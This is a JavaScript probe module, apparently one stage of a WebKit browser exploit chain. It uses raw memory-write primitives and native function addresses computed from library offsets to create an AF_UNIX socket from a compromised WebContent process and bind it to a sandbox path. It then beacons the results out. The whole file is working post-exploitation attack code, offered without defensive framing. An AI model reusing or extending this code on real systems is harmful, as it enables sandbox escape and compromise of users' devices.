// probe260 — AF_UNIX bind gate on /user/system/webkit/webbrowser.
// probe210 listed shell/ and webbrowser/ under /user/system/webkit; the
// WebContent process is the webbrowser, so this child dir may be writable even
// though the parent is not.
const P260_PATH = '/user/system/webkit/webbrowser/p260_' + ((typeof KEY_NONCE === 'number' ? KEY_NONCE : 0) >>> 0).toString(16);

globalThis.POC_ROUNDS = 2;
globalThis.POC_QUIET = false;

let P260_fd = -1, P260_bind = -2;

function P260_prev(i) {
  const v = globalThis.POC_PREV;
  if (!v || v[i] === null || v[i] === undefined) return null;
  return BigInt.asIntN(64, v[i]);
}
function P260_sa(path) {
  const p = malloc(2 + path.length + 1);
  write8(p, 2 + path.length + 1);
  write8(p + 1, 1);
  for (let i = 0; i < path.length; i++) write8(p + 2 + i, path.charCodeAt(i) & 0xff);
  write8(p + 2 + path.length, 0);
  return { p, len: 2 + path.length + 1 };
}
function poc_prepare() {
  globalThis.P260_SA = P260_sa(P260_PATH);
  globalThis.PROBE_OUTPUTS = [];
}
function poc_run() {
  const t = native_context.targets;
  const b = Number(t.errno_fn) - OFFSETS.lk_errno;
  const S = (rva) => b + rva;
  const round = globalThis.POC_ROUND;
  if (round === 0) {
    return [
      { address: S(0x1bb10), args: [1, 1, 0], tag: 'srv' },
      { address: t.errno_fn, args: [], tag: 'errno' },
    ];
  }
  const fdN = P260_prev(1);
  P260_fd = fdN === null ? -1 : Number(fdN);
  const sa = globalThis.P260_SA;
  return [
    { address: S(0x1d210), args: [P260_fd, sa.p, sa.len], tag: 'bind' },
    { address: t.errno_fn, args: [], tag: 'errno' },
  ];
}
function poc_done() { return globalThis.POC_ROUND + 1 >= 2; }
function poc_finish() {
  const v = globalThis.POC_PREV;
  if (v && v[1] !== null && v[1] !== undefined) P260_bind = Number(BigInt.asIntN(64, v[1]));
  beacon('P260', `path=${P260_PATH}|fd=${P260_fd}|bind=${P260_bind}`);
}
